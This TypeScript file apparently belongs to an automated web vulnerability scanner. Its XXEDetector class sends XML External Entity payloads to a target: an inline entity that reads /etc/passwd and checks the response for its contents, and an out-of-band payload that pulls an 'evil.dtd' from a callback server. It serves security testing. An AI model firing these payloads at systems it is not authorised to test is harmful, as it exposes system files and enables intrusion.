import type { RequestCoordinator } from '../shared/request-coordinator';
import type { HttpRequest, HttpResponse } from '../shared/types/common';
import type { OOBServer } from '../../../tools/oob-server';

export interface XXEResult {
  detected: boolean;
  technique: 'inline' | 'oob' | 'none';
  confidence: number;
  payload: string | null;
  evidence_response: HttpResponse | null;
}

export class XXEDetector {
  constructor(
    private coordinator: RequestCoordinator,
    private agent_id: string,
    private oob: OOBServer | null = null,
  ) {}

  async detect(base: HttpRequest): Promise<XXEResult> {
    // content-type이 XML이 아니면 application/xml로 오버라이드 시도
    const headers = { ...base.headers, 'Content-Type': 'application/xml' };

    // Inline (file:///etc/passwd)
    const inline_payload =
      '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><test>&xxe;</test>';
    try {
      const resp = await this.coordinator.execute(this.agent_id, {
        ...base,
        method: base.method.toUpperCase() === 'GET' ? 'POST' : base.method,
        headers,
        body: inline_payload,
      });
      if (/root:.*:0:0:|daemon:.*:\/usr\/sbin/.test(resp.body)) {
        return {
          detected: true,
          technique: 'inline',
          confidence: 0.97,
          payload: inline_payload,
          evidence_response: resp,
        };
      }
    } catch {
      // ignore
    }

    // OOB (external DTD)
    if (this.oob) {
      const token = this.oob.issue_token();
      const dtd_url = token.http_url.replace(/\/$/, '') + '/evil.dtd';
      const oob_payload = `<?xml version="1.0"?><!DOCTYPE test [<!ENTITY % xxe SYSTEM "${dtd_url}"> %xxe;]><test>probe</test>`;
      try {
        await this.coordinator.execute(this.agent_id, {
          ...base,
          method: base.method.toUpperCase() === 'GET' ? 'POST' : base.method,
          headers,
          body: oob_payload,
        });
        const cb = await this.oob.wait_for_callback(token.token, 10_000);
        if (cb) {
          return {
            detected: true,
            technique: 'oob',
            confidence: 0.96,
            payload: oob_payload,
            evidence_response: null,
          };
        }
      } catch {
        // ignore
      }
    }

    return {
      detected: false,
      technique: 'none',
      confidence: 0,
      payload: null,
      evidence_response: null,
    };
  }
}
